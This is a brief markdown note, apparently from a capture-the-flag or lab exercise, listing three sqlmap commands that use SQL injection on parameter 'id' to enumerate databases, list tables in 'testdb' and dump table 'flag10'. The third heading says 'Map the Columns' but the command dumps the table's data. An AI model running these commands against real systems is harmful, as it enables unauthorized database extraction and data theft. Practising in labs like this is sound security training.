# small pieces

Find the Databases:

```bash
sqlmap -r req.txt -p id --dbs
```

List the Tables::

```bash
sqlmap -r req.txt -p id -D testdb --tables
```

Map the Columns::

```bash
sqlmap -r req.txt -p id -D testdb -T flag10 --dump
```
